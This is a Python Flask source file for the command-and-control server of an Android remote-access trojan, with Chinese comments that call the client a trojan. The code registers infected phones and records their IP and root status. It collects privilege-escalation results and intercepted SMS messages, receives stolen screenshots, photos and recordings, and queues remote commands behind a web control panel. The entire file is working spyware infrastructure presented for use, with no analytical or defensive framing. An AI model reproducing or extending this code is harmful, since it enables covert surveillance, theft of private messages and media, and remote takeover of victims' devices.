#!/usr/bin/env python3
"""
C2 Server - Android RAT Control Server
接收木马回传的数据，下发命令，提供Web控制面板
"""
from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
import json
import os
import time
from datetime import datetime
from threading import Lock

app = Flask(__name__)
CORS(app)

# 数据存储
devices = {}  # device_id -> {info, last_seen, commands: [], results: []}
command_queue = {}  # device_id -> [commands]
data_lock = Lock()

UPLOAD_DIR = os.path.join(os.path.dirname(__file__), "uploads")
os.makedirs(UPLOAD_DIR, exist_ok=True)


@app.route("/register", methods=["POST"])
def register():
    """木马注册"""
    data = request.get_json()
    device_id = f"{data.get('model', 'unknown')}_{data.get('android_version', '0')}_{int(time.time())}"
    
    with data_lock:
        devices[device_id] = {
            "info": data,
            "last_seen": datetime.now().isoformat(),
            "registered": datetime.now().isoformat(),
            "commands_sent": 0,
            "results_received": 0
        }
        if device_id not in command_queue:
            command_queue[device_id] = []
    
    print(f"[+] 新设备注册: {device_id}")
    print(f"    型号: {data.get('model')}")
    print(f"    Android: {data.get('android_version')}")
    print(f"    IP: {data.get('ip_address')}")
    print(f"    Root: {data.get('is_rooted')}")
    
    return jsonify({"device_id": device_id, "status": "registered"})


@app.route("/priv", methods=["POST"])
def receive_priv():
    """接收提权结果"""
    data = request.get_json()
    print(f"[+] 提权结果: su={data.get('su_success')}, adb_wifi={data.get('adb_wifi_enabled')}")
    return jsonify({"status": "ok"})


@app.route("/commands", methods=["GET"])
def get_commands():
    """木马轮询命令"""
    # 简化版：返回所有队列的第一个命令
    with data_lock:
        for device_id, queue in command_queue.items():
            if queue:
                cmd = queue.pop(0)
                devices[device_id]["commands_sent"] += 1
                return jsonify(cmd)
    return jsonify(None)


@app.route("/result", methods=["POST"])
def receive_result():
    """接收命令执行结果"""
    data = request.get_json()
    action = data.get("action", "unknown")
    print(f"[+] 命令结果: {action}")
    if "output" in data:
        print(f"    输出: {data['output'][:200]}")
    return jsonify({"status": "ok"})


@app.route("/sms", methods=["POST"])
def receive_sms():
    """接收实时短信"""
    data = request.get_json()
    print(f"[+] 新短信: {data.get('sender')} -> {data.get('message')}")
    return jsonify({"status": "ok"})


@app.route("/upload", methods=["POST"])
def upload_file():
    """接收上传文件（截屏/照片/录音）"""
    file_path = request.headers.get("X-File-Path", f"upload_{int(time.time())}.bin")
    filename = os.path.basename(file_path)
    save_path = os.path.join(UPLOAD_DIR, filename)
    
    with open(save_path, "wb") as f:
        f.write(request.get_data())
    
    print(f"[+] 文件上传: {filename} ({len(request.get_data())} bytes)")
    return jsonify({"status": "ok", "filename": filename})


# ==================== Web控制面板API ====================

@app.route("/api/devices", methods=["GET"])
def api_devices():
    """获取设备列表"""
    with data_lock:
        return jsonify([
            {
                "id": did,
                "model": dev["info"].get("model"),
                "android": dev["info"].get("android_version"),
                "ip": dev["info"].get("ip_address"),
                "rooted": dev["info"].get("is_rooted"),
                "last_seen": dev["last_seen"],
                "commands_sent": dev["commands_sent"]
            }
            for did, dev in devices.items()
        ])


@app.route("/api/devices/<device_id>", methods=["GET"])
def api_device_detail(device_id):
    """获取设备详情"""
    with data_lock:
        if device_id in devices:
            return jsonify(devices[device_id])
    return jsonify({"error": "not_found"}), 404


@app.route("/api/command", methods=["POST"])
def api_send_command():
    """下发命令"""
    data = request.get_json()
    device_id = data.get("device_id")
    action = data.get("action")
    params = data.get("params", {})
    
    command = {"action": action, **params}
    
    with data_lock:
        if device_id not in command_queue:
            command_queue[device_id] = []
        command_queue[device_id].append(command)
    
    print(f"[+] 下发命令: {device_id} -> {action}")
    return jsonify({"status": "queued"})


@app.route("/api/uploads", methods=["GET"])
def api_uploads():
    """列出上传的文件"""
    files = []
    for f in os.listdir(UPLOAD_DIR):
        fp = os.path.join(UPLOAD_DIR, f)
        files.append({
            "name": f,
            "size": os.path.getsize(fp),
            "modified": datetime.fromtimestamp(os.path.getmtime(fp)).isoformat()
        })
    return jsonify(files)


@app.route("/uploads/<filename>")
def serve_upload(filename):
    return send_from_directory(UPLOAD_DIR, filename)


# 静态文件
@app.route("/")
def index():
    return send_from_directory("../panel", "index.html")


@app.route("/<path:path>")
def static_files(path):
    return send_from_directory("../panel", path)


if __name__ == "__main__":
    import sys
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 5000
    print(f"[*] C2 Server 启动在 0.0.0.0:{port}")
    print(f"[*] Web面板: http://0.0.0.0:{port}/")
    print(f"[*] 上传目录: {UPLOAD_DIR}")
    app.run(host="0.0.0.0", port=port, debug=False, threaded=True)
